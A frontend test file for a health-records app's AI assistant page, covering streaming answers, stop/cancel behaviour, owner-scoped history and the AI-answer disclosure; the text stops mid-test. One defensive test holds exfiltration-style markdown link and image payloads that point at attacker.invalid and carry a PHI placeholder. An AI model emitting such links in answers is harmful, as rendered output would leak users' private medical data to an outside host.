import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, cleanup, fireEvent, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import type { ReactNode } from "react";
import { MemoryRouter } from "react-router-dom";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { ApiError, api, assistantChatStream } from "@/lib/api";
import {
  AI_ANSWER_DISCLOSURE,
  ASSISTANT_QUESTIONS,
  answerSourceNote,
  followUpQuestions,
  NO_AI_MODEL_NOTE,
  showsAiDisclosure,
  sourcesToList,
} from "@/lib/assistantDisclosure";
import { downloadGeneratedFile } from "@/lib/utils";
import { ASK_TOPICS, AssistantPage } from "./AssistantPage";

// The assistant answer once had no Stop, was not cancelled when the
// page went away, and "New" left the composer locked behind a stream that was still running.

const owner = vi.hoisted(() => ({ userId: "u1", familyId: "f1" }));
vi.mock("@/providers/AuthProvider", () => ({ useAuth: () => ({ user: { id: owner.userId } }) }));
vi.mock("@/providers/UnitProvider", () => ({
  useUnit: () => ({ activeUnit: { id: owner.familyId, role: "member" } }),
}));
beforeEach(() => {
  owner.userId = "u1";
  owner.familyId = "f1";
  vi.mocked(api.getAssistantThread).mockReset();
  vi.mocked(api.deleteAssistantThread).mockReset();
});
vi.mock("@/lib/utils", async (original) => ({
  ...(await original<typeof import("@/lib/utils")>()),
  downloadGeneratedFile: vi.fn(),
}));
vi.mock("@/components/WriteGate", () => ({
  WriteGate: ({ children }: { children: ReactNode }) => children,
}));
vi.mock("@/lib/api", async (original) => {
  const actual = await original<typeof import("@/lib/api")>();
  return {
    ...actual,
    assistantChatStream: vi.fn(),
    api: {
      ...actual.api,
      assistantStatus: vi.fn(),
      listAssistantThreads: vi.fn(),
      listMembers: vi.fn(),
      getAssistantThread: vi.fn(),
      deleteAssistantThread: vi.fn(),
    },
  };
});

beforeAll(() => {
  // jsdom has no element scrolling; the page scrolls the conversation after every token.
  Element.prototype.scrollTo ??= vi.fn() as unknown as typeof Element.prototype.scrollTo;
});
afterEach(() => {
  cleanup();
  vi.clearAllMocks();
  // clearAllMocks keeps queued `mockImplementationOnce` answers, which would leak into the next test.
  vi.mocked(assistantChatStream).mockReset();
});

const QUESTION = "Summarise my recent lab results";
const ERROR_COPY = "Something went wrong answering that. Please try again.";

/** An answer that streams one token and then stays open until its signal aborts — which is
 *  exactly what the real `assistantChatStream` does with a caller's Stop (a raw AbortError). */
function hangingStream(): { signal: () => AbortSignal | undefined } {
  let seen: AbortSignal | undefined;
  vi.mocked(assistantChatStream).mockImplementation((_f, _b, onToken, signal) => {
    seen = signal;
    onToken("The latest panel was");
    return new Promise((_resolve, reject) => {
      signal?.addEventListener("abort", () =>
        reject(new DOMException("The operation was aborted.", "AbortError")),
      );
    });
  });
  return { signal: () => seen };
}

function renderPage(
  threads: Awaited<ReturnType<typeof api.listAssistantThreads>> = [],
  status: { configured?: boolean; reachable: boolean; chat_provider: string } = { reachable: true, chat_provider: "extractive" },
) {
  vi.mocked(api.assistantStatus).mockResolvedValue({ configured: true, ...status } as Awaited<ReturnType<typeof api.assistantStatus>>);
  vi.mocked(api.listAssistantThreads).mockResolvedValue(threads);
  vi.mocked(api.listMembers).mockResolvedValue([]);
  const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: 0 } } });
  const page = () => (
    <QueryClientProvider client={client}>
      <MemoryRouter>
        <AssistantPage />
      </MemoryRouter>
    </QueryClientProvider>
  );
  const view = render(page());
  return { ...view, client, rerenderPage: () => view.rerender(page()) };
}

async function askAndWaitForTheFirstToken() {
  fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
  await screen.findByText(/The latest panel was/);
}

describe("AssistantPage — an answer in flight", () => {
  it("theStopButtonEndsTheAnswerWithoutCallingItAnError", async () => {
    const stream = hangingStream();
    renderPage();
    await askAndWaitForTheFirstToken();

    fireEvent.click(screen.getByRole("button", { name: "Stop answering" }));

    expect(stream.signal()?.aborted).toBe(true);
    // The partial answer stays, marked as incomplete — a Stop is not a failure.
    expect(await screen.findByText(/Stopped — this answer is incomplete/)).toBeTruthy();
    expect(screen.getByText(/The latest panel was/)).toBeTruthy();
    expect(screen.queryByText(ERROR_COPY)).toBeNull();
    // …and the composer is free again.
    fireEvent.change(screen.getByLabelText("Ask about your records"), { target: { value: "And my iron?" } });
    expect(screen.getByRole("button", { name: "Send" }).hasAttribute("disabled")).toBe(false);
  });

  it("newChatDuringAnAnswerCancelsItAndFreesTheComposer", async () => {
    const stream = hangingStream();
    renderPage();
    await askAndWaitForTheFirstToken();

    fireEvent.click(screen.getByRole("button", { name: "New" }));

    expect(stream.signal()?.aborted).toBe(true);
    fireEvent.change(screen.getByLabelText("Ask about your records"), { target: { value: "Hello" } });
    await waitFor(() =>
      expect(screen.getByRole("button", { name: "Send" }).hasAttribute("disabled")).toBe(false),
    );
    // The abandoned answer writes nothing into the new conversation.
    expect(screen.queryByText(ERROR_COPY)).toBeNull();
    expect(screen.queryByText(/Stopped/)).toBeNull();
    expect(screen.queryByText(/The latest panel was/)).toBeNull();
  });

  it("openingAnotherConversationCancelsTheAnswer", async () => {
    const stream = hangingStream();
    vi.mocked(api.getAssistantThread).mockResolvedValue({
      id: "t-old",
      messages: [
        { role: "user", content: "Old question" },
        { role: "assistant", content: "Old answer" },
      ],
    } as unknown as Awaited<ReturnType<typeof api.getAssistantThread>>);
    renderPage([
      { id: "t-old", title: "Earlier chat", member_name: null, updated_at: "2026-09-01T10:00:00Z" },
    ] as Awaited<ReturnType<typeof api.listAssistantThreads>>);
    await askAndWaitForTheFirstToken();

    fireEvent.click(screen.getByRole("button", { name: "History" }));
    fireEvent.click(await screen.findByText("Earlier chat"));

    expect(stream.signal()?.aborted).toBe(true);
    expect(await screen.findByText("Old answer")).toBeTruthy();
    expect(screen.queryByText(ERROR_COPY)).toBeNull();
    expect(screen.queryByText(/Stopped/)).toBeNull();
  });

  it("leavingThePageCancelsTheAnswer", async () => {
    const stream = hangingStream();
    const view = renderPage();
    await askAndWaitForTheFirstToken();

    act(() => view.unmount());

    expect(stream.signal()?.aborted).toBe(true);
  });

  it("stopFreesTheComposerEvenWhileTheAnswerIsStuck", async () => {
    // An answer waiting on a token refresh does not see its signal until the refresh ends (up to
    // 30 s later), so it cannot be what ends the Stop.
    vi.mocked(assistantChatStream).mockImplementation((_f, _b, onToken) => {
      onToken("The latest panel was");
      return new Promise(() => {});
    });
    renderPage();
    await askAndWaitForTheFirstToken();

    fireEvent.click(screen.getByRole("button", { name: "Stop answering" }));

    expect(screen.getByText(/Stopped — this answer is incomplete/)).toBeTruthy();
    fireEvent.change(screen.getByLabelText("Ask about your records"), { target: { value: "And my iron?" } });
    expect(screen.getByRole("button", { name: "Send" }).hasAttribute("disabled")).toBe(false);
  });

  it("theSecondClickOfADoubleClickedSendDoesNotStopTheAnswer", async () => {
    const stream = hangingStream();
    renderPage();
    fireEvent.change(await screen.findByLabelText("Ask about your records"), { target: { value: QUESTION } });
    fireEvent.click(screen.getByRole("button", { name: "Send" }), { detail: 1 });
    await screen.findByText(/The latest panel was/);

    // Stop takes Send's place, so the second click of the double-click lands on it.
    fireEvent.click(screen.getByRole("button", { name: "Stop answering" }), { detail: 2 });

    expect(stream.signal()?.aborted).toBe(false);
    expect(screen.queryByText(/Stopped/)).toBeNull();
    // A click of its own still stops it.
    fireEvent.click(screen.getByRole("button", { name: "Stop answering" }), { detail: 1 });
    expect(stream.signal()?.aborted).toBe(true);
  });

  it("aSecondKeyboardActivationOfSendDoesNotStopTheAnswer", async () => {
    const stream = hangingStream();
    const user = userEvent.setup();
    renderPage();
    fireEvent.change(await screen.findByLabelText("Ask about your records"), { target: { value: QUESTION } });
    screen.getByRole("button", { name: "Send" }).focus();

    // Keyboard activation always has click count 0, so the double-click guard can't tell a second
    // Enter (or key auto-repeat) on a focused Send from a Stop of its own.
    await user.keyboard("{Enter}{Enter}");
    await screen.findByText(/The latest panel was/);

    expect(stream.signal()?.aborted).toBe(false);
    expect(screen.queryByText(/Stopped — this answer is incomplete/)).toBeNull();
    expect(assistantChatStream).toHaveBeenCalledTimes(1);
    // Focus goes back to the composer, where the next question is typed.
    expect(document.activeElement).toBe(screen.getByLabelText("Ask about your records"));
  });

  it("anAbandonedAnswerThatEndsLateLeavesTheNextAnswerAlone", async () => {
    let failFirst!: (e: unknown) => void;
    vi.mocked(assistantChatStream)
      // Deaf to its abort, like an answer waiting on a token refresh.
      .mockImplementationOnce((_f, _b, onToken) => {
        onToken("The latest panel was");
        return new Promise((_resolve, reject) => {
          failFirst = reject;
        });
      })
      .mockImplementationOnce((_f, _b, onToken) => {
        onToken("Your ferritin is");
        return new Promise(() => {});
      });
    renderPage();
    await askAndWaitForTheFirstToken();
    fireEvent.click(screen.getByRole("button", { name: "New" }));
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
    await screen.findByText(/Your ferritin is/);

    await act(async () => failFirst(new DOMException("The operation was aborted.", "AbortError")));

    // The first answer's ending belongs to a conversation that is no longer on screen.
    expect(screen.queryByText(/Stopped/)).toBeNull();
    expect(screen.queryByText(ERROR_COPY)).toBeNull();
    expect(screen.getByRole("button", { name: "Stop answering" })).toBeTruthy();
  });

  it("tryingAgainKeepsAQuestionThatIsBeingTyped", async () => {
    vi.mocked(assistantChatStream)
      .mockRejectedValueOnce(new Error("network"))
      .mockImplementationOnce(() => new Promise(() => {}));
    renderPage();
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
    await screen.findByText(ERROR_COPY);
    const composer = screen.getByLabelText("Ask about your records") as HTMLTextAreaElement;
    fireEvent.change(composer, { target: { value: "And my ferritin?" } });
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    await waitFor(() => expect(assistantChatStream).toHaveBeenCalledTimes(2));
    expect(composer.value).toBe("And my ferritin?");
  });

  it("aStoppedOrFailedTurnIsNotSentBackAsContext", async () => {
    vi.mocked(assistantChatStream)
      .mockRejectedValueOnce(new Error("network"))
      .mockImplementationOnce((_f, _b, onToken) => {
        onToken("The latest panel was");
        return new Promise(() => {});
      })
      .mockImplementationOnce(() => new Promise(() => {}));
    renderPage();
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
    await screen.findByText(ERROR_COPY);

    const ask = (q: string) => {
      fireEvent.change(screen.getByLabelText("Ask about your records"), { target: { value: q } });
      fireEvent.click(screen.getByRole("button", { name: "Send" }));
    };
    ask("And my iron?");
    await screen.findByText(/The latest panel was/);
    fireEvent.click(screen.getByRole("button", { name: "Stop answering" }));
    ask("And my vitamin D?");

    // The error copy and the cut-off answer are not things the model said; the server feeds a new
    // conversation's `history` straight to it. The questions that led to them go with them.
    const historyOf = (call: number) => vi.mocked(assistantChatStream).mock.calls[call][1].history;
    expect(historyOf(1)).toEqual([]);
    expect(historyOf(2)).toEqual([]);
  });

  it("aDroppedAnswerStillSaysSomethingWentWrong", async () => {
    vi.mocked(assistantChatStream).mockRejectedValue(new Error("network"));
    renderPage();
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));

    expect(await screen.findByText(ERROR_COPY)).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Stop answering" })).toBeNull();
  });
});

it("keeps streamed model destinations inert while structured document citations stay usable", async () => {
  const documentId = "11111111-1111-4111-8111-111111111111";
  const chunks = [
    '[Read **this**](https://attacker.invalid/?record=PHI_SENTINEL "hidden")',
    ' ![Alt](https://attacker.invalid/PHI_SENTINEL)',
  ];
  const result = {
    thread_id: "t-citation",
    citations: [{ kind: "document", source_id: documentId, source: "Lab report" }],
  } as Awaited<ReturnType<typeof assistantChatStream>>;
  vi.mocked(assistantChatStream).mockImplementation(async (_f, _b, onToken) => {
    chunks.forEach(onToken);
    // Completion persists the thread; an authoritative list omission now revokes it.
    vi.mocked(api.listAssistantThreads).mockResolvedValue([
      { ...privateThreads[0], id: result.thread_id, title: "Lab conversation" },
    ]);
    return result;
  });
  vi.mocked(api.getAssistantThread).mockResolvedValue({
    ...privateDetail, id: result.thread_id,
    messages: [{ role: "assistant", content: chunks.join(""), citations: result.citations }],
  } as typeof privateDetail);
  const { container, client } = renderPage();
  fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
  await waitFor(() => expect(client.isFetching()).toBe(0));
  const citation = await screen.findByRole("link", { name: /Lab report/ });
  expect(citation.getAttribute("href")).toBe(`/documents/${documentId}`);
  expect(screen.getByText("this").tagName).toBe("STRONG");
  expect(container.querySelector('a[href*="attacker"],img[src*="attacker"],[title="hidden"]')).toBeNull();
  expect(container.innerHTML).not.toContain("PHI_SENTINEL");
  fireEvent.click(citation);
  expect(container.innerHTML).not.toContain("attacker.invalid");
});

const UNAVAILABLE = "This conversation is no longer available. Start a new conversation.";
const privateThreads = [
  { id: "t-old", title: "old private title", member_name: null, updated_at: "2026-09-01T10:00:00Z" },
  { id: "t-other", title: "unrelated title", member_name: null, updated_at: "2026-09-01T10:00:00Z" },
] as Awaited<ReturnType<typeof api.listAssistantThreads>>;
const privateDetail = {
  id: "t-old", messages: [{ role: "assistant", content: "old private answer" }],
} as Awaited<ReturnType<typeof api.getAssistantThread>>;
async function openPrivateThread() {
  fireEvent.click(await screen.findByRole("button", { name: "History" }));
  fireEvent.click(await screen.findByText("old private title"));
}
function ask(question = "Continue") {
  fireEvent.change(screen.getByLabelText("Ask about your records"), { target: { value: question } });
  fireEvent.click(screen.getByRole("button", { name: "Send" }));
}

describe("Assistant conversation authority", () => {
  it.each([404, 409])("clears private history, title and payload after append refusal %s", async (status) => {
    vi.mocked(api.getAssistantThread).mockResolvedValue(privateDetail);
    vi.mocked(assistantChatStream).mockRejectedValueOnce(new ApiError(status, "conversation not found",
      status === 409 ? { code: "conversation_history_unavailable" } : undefined));
    const { client } = renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    ask();
    await screen.findByText(UNAVAILABLE);
    expect(screen.queryByText("old private answer")).toBeNull();
    expect(client.getQueryData(["assistant-thread", "u1", "f1", "t-old"])).toBeUndefined();
    fireEvent.click(screen.getByRole("button", { name: "History" }));
    expect(screen.queryByText("old private title")).toBeNull();
    expect(screen.getByText("unrelated title")).toBeTruthy();
    vi.mocked(assistantChatStream).mockImplementationOnce(() => new Promise(() => {}));
    ask("A fresh question");
    const body = vi.mocked(assistantChatStream).mock.calls[1][1];
    expect(body.thread_id).toBeUndefined();
    expect(body.history).toEqual([]);
  });

  it("evicts cached detail when a same-author refresh becomes unavailable", async () => {
    vi.mocked(api.getAssistantThread).mockResolvedValueOnce(privateDetail)
      .mockRejectedValueOnce(new ApiError(404, "conversation not found"));
    const { client } = renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-thread"] }); });
    await screen.findByText(UNAVAILABLE);
    expect(screen.queryByText("old private answer")).toBeNull();
    expect(client.getQueriesData({ queryKey: ["assistant-thread"] }).every(([, data]) => !data)).toBe(true);
  });

  it("ignores a late detail after selecting a fresh conversation", async () => {
    let resolve!: (detail: typeof privateDetail) => void;
    vi.mocked(api.getAssistantThread).mockImplementationOnce(() => new Promise((r) => { resolve = r; }));
    renderPage(privateThreads);
    await openPrivateThread();
    fireEvent.click(screen.getByRole("button", { name: "New" }));
    await act(async () => resolve(privateDetail));
    expect(screen.queryByText("old private answer")).toBeNull();
  });

  it.each(["account", "family"])("ignores tokens and completion after a %s switch", async (kind) => {
    let token!: (text: string) => void;
    let resolve!: (value: { thread_id: string; citations: [] }) => void;
    vi.mocked(assistantChatStream).mockImplementationOnce((_f, _b, cb) => {
      token = cb; cb("old private answer");
      return new Promise((r) => { resolve = r; });
    });
    const view = renderPage(privateThreads);
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
    await screen.findByText("old private answer");
    if (kind === "account") owner.userId = "u2"; else owner.familyId = "f2";
    view.rerenderPage();
    await act(async () => { token("late private token"); resolve({ thread_id: "t-old", citations: [] }); });
    expect(screen.queryByText(/old private answer|late private token/)).toBeNull();
    expect(screen.queryByRole("button", { name: "Stop answering" })).toBeNull();
  });

  it("keeps history after transient detail failure", async () => {
    vi.mocked(api.getAssistantThread).mockResolvedValueOnce(privateDetail).mockRejectedValueOnce(new Error("network"));
    const { client } = renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-thread"] }); });
    expect(screen.getByText("old private answer")).toBeTruthy();
    expect(screen.queryByText(UNAVAILABLE)).toBeNull();
  });
});

describe("Assistant typed stream refusal", () => {
  it.each(["conversation_unavailable", undefined])("only clears history for typed SSE code %s", async (code) => {
    vi.mocked(api.getAssistantThread).mockResolvedValue(privateDetail);
    vi.mocked(assistantChatStream).mockRejectedValueOnce(new ApiError(500, UNAVAILABLE, code ? { code } : undefined));
    renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    ask();
    await screen.findByText(code ? UNAVAILABLE : ERROR_COPY);
    expect(!!screen.queryByText("old private answer")).toBe(!code);
  });
});

describe("Assistant owner-scoped history", () => {
  it.each(["account", "family"])("drops a pending detail on %s switch with reused thread ID", async (kind) => {
    let resolve!: (detail: typeof privateDetail) => void;
    vi.mocked(api.getAssistantThread).mockImplementationOnce(() => new Promise((r) => { resolve = r; }))
      .mockResolvedValue({ ...privateDetail, messages: [{ role: "assistant", content: "new owner answer" }] } as typeof privateDetail);
    const view = renderPage(privateThreads);
    await openPrivateThread();
    await waitFor(() => expect(api.getAssistantThread).toHaveBeenCalledTimes(1));
    if (kind === "account") owner.userId = "u2"; else owner.familyId = "f2";
    view.rerenderPage();
    await openPrivateThread();
    await screen.findByText("new owner answer");
    await act(async () => resolve(privateDetail));
    expect(screen.queryByText("old private answer")).toBeNull();
    expect(screen.getByText("new owner answer")).toBeTruthy();
  });

  it("shows the fixed refusal for unavailable initial detail and preserves other titles", async () => {
    vi.mocked(api.getAssistantThread).mockRejectedValue(new ApiError(404, "conversation not found"));
    renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText(UNAVAILABLE);
    fireEvent.click(screen.getByRole("button", { name: "History" }));
    expect(screen.queryByText("old private title")).toBeNull();
    expect(screen.getByText("unrelated title")).toBeTruthy();
  });

  it("same-author refresh hydrates a successful answer", async () => {
    vi.mocked(api.getAssistantThread).mockResolvedValueOnce(privateDetail).mockResolvedValueOnce({
      ...privateDetail, messages: [{ role: "assistant", content: "fresh answer" }],
    } as typeof privateDetail);
    const { client } = renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-thread"] }); });
    await screen.findByText("fresh answer");
    expect(screen.queryByText(UNAVAILABLE)).toBeNull();
  });

  it("429 keeps established transient failure behavior and the selected history", async () => {
    vi.mocked(api.getAssistantThread).mockResolvedValue(privateDetail);
    vi.mocked(assistantChatStream).mockRejectedValueOnce(new ApiError(429, "rate limited"));
    renderPage(privateThreads);
    await openPrivateThread();
    await screen.findByText("old private answer");
    ask();
    await screen.findByText(ERROR_COPY);
    expect(screen.getByText("old private answer")).toBeTruthy();
    expect(screen.queryByText(UNAVAILABLE)).toBeNull();
  });
});

it("a fresh successful conversation keeps its persisted thread and answer", async () => {
  vi.mocked(assistantChatStream).mockImplementationOnce(async (_f, _b, token) => {
    token("Fresh successful answer");
    return { thread_id: "t-fresh", citations: [] };
  }).mockImplementationOnce(() => new Promise(() => {}));
  vi.mocked(api.getAssistantThread).mockResolvedValue({
    ...privateDetail, id: "t-fresh", messages: [{ role: "assistant", content: "Fresh successful answer" }],
  } as typeof privateDetail);
  renderPage([{ ...privateThreads[0], id: "t-fresh", title: "Fresh conversation" }]);
  fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
  await screen.findByText("Fresh successful answer");
  await waitFor(() => expect(screen.queryByRole("button", { name: "Stop answering" })).toBeNull());
  ask("Continue the new thread");
  expect(vi.mocked(assistantChatStream).mock.calls[1][1]).toMatchObject({ thread_id: "t-fresh" });
});

it("a late refusal cannot clear the same thread reopened in a new generation", async () => {
  let reject!: (error: Error) => void;
  vi.mocked(api.getAssistantThread).mockImplementationOnce(() => new Promise((_resolve, fail) => { reject = fail; }))
    .mockResolvedValue({ ...privateDetail, messages: [{ role: "assistant", content: "Reopened answer" }] } as typeof privateDetail);
  renderPage(privateThreads);
  await openPrivateThread();
  await waitFor(() => expect(api.getAssistantThread).toHaveBeenCalledTimes(1));
  fireEvent.click(screen.getByRole("button", { name: "New" }));
  await openPrivateThread();
  await act(async () => reject(new ApiError(404, "conversation not found")));
  await screen.findByText("Reopened answer");
  expect(screen.queryByText(UNAVAILABLE)).toBeNull();
});

it("deleting an unavailable history item preserves the unrelated selected conversation", async () => {
  vi.mocked(api.getAssistantThread).mockResolvedValue({
    ...privateDetail, id: "t-other", messages: [{ role: "assistant", content: "Unrelated answer" }],
  } as typeof privateDetail);
  vi.mocked(api.deleteAssistantThread).mockRejectedValueOnce(new ApiError(404, "conversation not found"));
  renderPage(privateThreads);
  fireEvent.click(await screen.findByRole("button", { name: "History" }));
  fireEvent.click(await screen.findByText("unrelated title"));
  await screen.findByText("Unrelated answer");
  fireEvent.click(screen.getByRole("button", { name: "History" }));
  fireEvent.click(screen.getAllByRole("button", { name: "Delete conversation" })[0]);
  fireEvent.click(await screen.findByRole("button", { name: "Delete" }));
  await screen.findByText(UNAVAILABLE);
  expect(screen.queryByText("old private title")).toBeNull();
  expect(screen.getByText("unrelated title")).toBeTruthy();
  expect(screen.getByText("Unrelated answer")).toBeTruthy();
});

it("a list 404 clears the current family conversation scope without ending the session", async () => {
  vi.mocked(api.getAssistantThread).mockResolvedValue(privateDetail);
  const { client } = renderPage(privateThreads);
  await openPrivateThread();
  await screen.findByText("old private answer");
  vi.mocked(api.listAssistantThreads).mockRejectedValueOnce(new ApiError(404, "conversation not found"));
  await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-threads"] }); });
  await screen.findByText(UNAVAILABLE);
  expect(screen.queryByText("old private answer")).toBeNull();
  fireEvent.click(screen.getByRole("button", { name: "History" }));
  expect(screen.queryByText("old private title")).toBeNull();
  expect(screen.queryByText("unrelated title")).toBeNull();
  expect(client.getQueriesData({ queryKey: ["assistant-thread", "u1", "f1"] }).every(([, data]) => !data)).toBe(true);
});

it("an authoritative list omission clears only the unavailable selected conversation", async () => {
  vi.mocked(api.getAssistantThread).mockResolvedValue(privateDetail);
  const { client } = renderPage(privateThreads);
  await openPrivateThread();
  await screen.findByText("old private answer");
  vi.mocked(api.listAssistantThreads).mockResolvedValueOnce([privateThreads[1]]);
  await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-threads"] }); });
  await screen.findByText(UNAVAILABLE);
  expect(screen.queryByText("old private answer")).toBeNull();
  fireEvent.click(screen.getByRole("button", { name: "History" }));
  expect(screen.queryByText("old private title")).toBeNull();
  expect(screen.getByText("unrelated title")).toBeTruthy();
});

it("a pre-completion list omission cannot revoke a new conversation but a fresh omission can", async () => {
  let resolveInitial!: (threads: Awaited<ReturnType<typeof api.listAssistantThreads>>) => void;
  vi.mocked(api.listAssistantThreads).mockImplementationOnce(() => new Promise((resolve) => {
    resolveInitial = resolve;
  }));
  vi.mocked(assistantChatStream).mockImplementationOnce(async (_f, _b, token) => {
    token("New private answer");
    return { thread_id: "t-new", citations: [] };
  }).mockImplementationOnce(() => new Promise(() => {}));
  vi.mocked(api.getAssistantThread).mockResolvedValue({
    ...privateDetail, id: "t-new", messages: [{ role: "assistant", content: "New private answer" }],
  } as typeof privateDetail);
  const { client } = renderPage();
  await waitFor(() => expect(api.listAssistantThreads).toHaveBeenCalledTimes(1));
  fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
  await screen.findByText("New private answer");
  await waitFor(() => expect(screen.queryByRole("button", { name: "Stop answering" })).toBeNull());

  // TanStack reuses this pending pre-done request for the completion invalidation.
  await act(async () => resolveInitial([]));
  await waitFor(() => expect(client.isFetching({ queryKey: ["assistant-threads"] })).toBe(0));
  expect(screen.getByText("New private answer")).toBeTruthy();
  expect(screen.queryByText(UNAVAILABLE)).toBeNull();
  ask("Continue the new thread");
  expect(vi.mocked(assistantChatStream).mock.calls[1][1]).toMatchObject({ thread_id: "t-new" });

  await act(async () => { await client.invalidateQueries({ queryKey: ["assistant-threads"] }); });
  await screen.findByText(UNAVAILABLE);
  expect(screen.queryByText("New private answer")).toBeNull();
});

it("a post-completion list omission clears a newly ineligible conversation", async () => {
  vi.mocked(assistantChatStream).mockImplementationOnce(async (_f, _b, token) => {
    token("New private answer");
    return { thread_id: "t-new", citations: [] };
  });
  vi.mocked(api.getAssistantThread).mockResolvedValue({
    ...privateDetail, id: "t-new", messages: [{ role: "assistant", content: "New private answer" }],
  } as typeof privateDetail);
  renderPage();
  fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
  await screen.findByText(UNAVAILABLE);
  expect(screen.queryByText("New private answer")).toBeNull();
});

// People are told plainly that a generative provider's answers are machine-written and
// can be wrong. TWIN: Android AssistantDisclosureTest.kt (same sentence, same rule).
describe("AssistantPage — AI answer disclosure", () => {
  it("pins the exact sentence and when it applies", () => {
    expect(AI_ANSWER_DISCLOSURE).toBe(
      "Answers are written by an AI model and can be wrong. Check anything important against your records or with a clinician.",
    );
    expect(showsAiDisclosure({ reachable: true, chat_provider: "openai" })).toBe(true);
    expect(showsAiDisclosure({ reachable: true, chat_provider: "extractive" })).toBe(false);
    expect(showsAiDisclosure({ reachable: false, chat_provider: "openai" })).toBe(false);
    expect(showsAiDisclosure({ reachable: true, chat_provider: "" })).toBe(false);
    expect(showsAiDisclosure(null)).toBe(false);
    expect(showsAiDisclosure(undefined)).toBe(false);
  });

  it("shows the disclosure in the grounding banner with a generative provider", async () => {
    renderPage([], { reachable: true, chat_provider: "openai" });
    expect(await screen.findByText(AI_ANSWER_DISCLOSURE)).toBeTruthy();
    expect(screen.getByText("AI answers (openai)")).toBeTruthy();
  });

  it("does not show it in extractive mode or while the service is offline", async () => {
    renderPage();
    await screen.findByText(NO_AI_MODEL_NOTE);
    expect(screen.queryByText(AI_ANSWER_DISCLOSURE)).toBeNull();
    cleanup();
    renderPage([], { reachable: false, chat_provider: "openai" });
    await waitFor(() => expect(api.assistantStatus).toHaveBeenCalledTimes(2));
    await screen.findByText(/^Answers come only from your records/);
    expect(screen.queryByText(NO_AI_MODEL_NOTE)).toBeNull();
    expect(screen.queryByText(AI_ANSWER_DISCLOSURE)).toBeNull();
  });

  it("says so when no model writes the answers, without calling it a fault", () => {
    expect(NO_AI_MODEL_NOTE).toBe("Answers quote your records directly. No AI model is used.");
    expect(answerSourceNote(undefined)).toBeNull();
    expect(answerSourceNote({ configured: true, reachable: true, chat_provider: "openai" })).toBe(AI_ANSWER_DISCLOSURE);
    expect(answerSourceNote({ configured: true, reachable: true, chat_provider: "extractive" })).toBe(NO_AI_MODEL_NOTE);
    expect(answerSourceNote({ configured: true, reachable: false, chat_provider: "openai" })).toBeNull();
    expect(answerSourceNote({ configured: false, reachable: false, chat_provider: "extractive" })).toBe(NO_AI_MODEL_NOTE);
  });

  // TWIN: Android AssistantDisclosureTest.kt ↔ iOS AssistantDisclosureTests.swift.
  it("suggests the shared questions, and none twice", () => {
    expect(ASSISTANT_QUESTIONS).toEqual([
      "Summarise my recent lab results",
      "What medications am I taking?",
      "What allergies are on record?",
      "Which vaccinations are on record?",
      "Which results were outside their reference range?",
      "What conditions are on record?",
      "What are my latest measurements?",
      "Which supplements am I taking?",
      "How have I been sleeping?",
    ]);
    expect(ASK_TOPICS.flatMap((t) => t.questions).sort()).toEqual([...ASSISTANT_QUESTIONS].sort());
    expect(followUpQuestions(["What medications am I taking?"])).toEqual([
      "Summarise my recent lab results",
      "What allergies are on record?",
      "Which vaccinations are on record?",
    ]);
    expect(followUpQuestions(ASSISTANT_QUESTIONS)).toEqual([]);
  });

  it("lists a source once, and a document always", () => {
    const panel = { source: "Lipids (05/01/2026)", kind: "lab_panel" };
    const letter = { source: "Clinic letter", kind: "document" };
    expect(
      sourcesToList("**Lipids (05/01/2026)**\n- LDL 2.9\n\n**Clinic letter**\nStable.", [panel, letter]),
    ).toEqual([letter]);
    expect(sourcesToList("Your LDL was 2.9.", [panel, letter])).toEqual([panel, letter]);
  });

  it.each([
    ["openai", true],
    ["extractive", false],
  ])("puts the disclosure in the exported transcript only when generative (%s)", async (provider, shown) => {
    const citations = [
      { source: "Iron panel", kind: "lab_panel", source_id: "lab-1" },
      { source: "Clinic letter", kind: "document", source_id: "doc-1" },
    ];
    vi.mocked(assistantChatStream).mockImplementationOnce(async (_f, _b, token) => {
      token("Your ferritin was 30.");
      return { thread_id: "t-1", citations };
    });
    vi.mocked(api.getAssistantThread).mockResolvedValue({
      id: "t-1",
      messages: [
        { role: "user", content: QUESTION },
        { role: "assistant", content: "Your ferritin was 30.", citations },
      ],
    } as Awaited<ReturnType<typeof api.getAssistantThread>>);
    // Listed, so the post-completion history read keeps the conversation on screen.
    const listed = [
      { id: "t-1", title: QUESTION, member_name: null, updated_at: "2026-09-01T10:00:00Z" },
    ] as Awaited<ReturnType<typeof api.listAssistantThreads>>;
    renderPage(listed, { reachable: true, chat_provider: provider });
    await screen.findByText(provider === "openai" ? "AI answers (openai)" : NO_AI_MODEL_NOTE);
    fireEvent.click(await screen.findByRole("button", { name: QUESTION }));
    await screen.findByText("Your ferritin was 30.");
    fireEvent.click(await screen.findByRole("button", { name: /Export/ }));
    const blob = vi.mocked(downloadGeneratedFile).mock.calls[0][2] as Blob;
    const text = await blob.text();
    expect(text.startsWith("# DossierMD assistant conversation\n\n")).toBe(true);
    expect(text.includes(AI_ANSWER_DISCLOSURE)).toBe(shown);
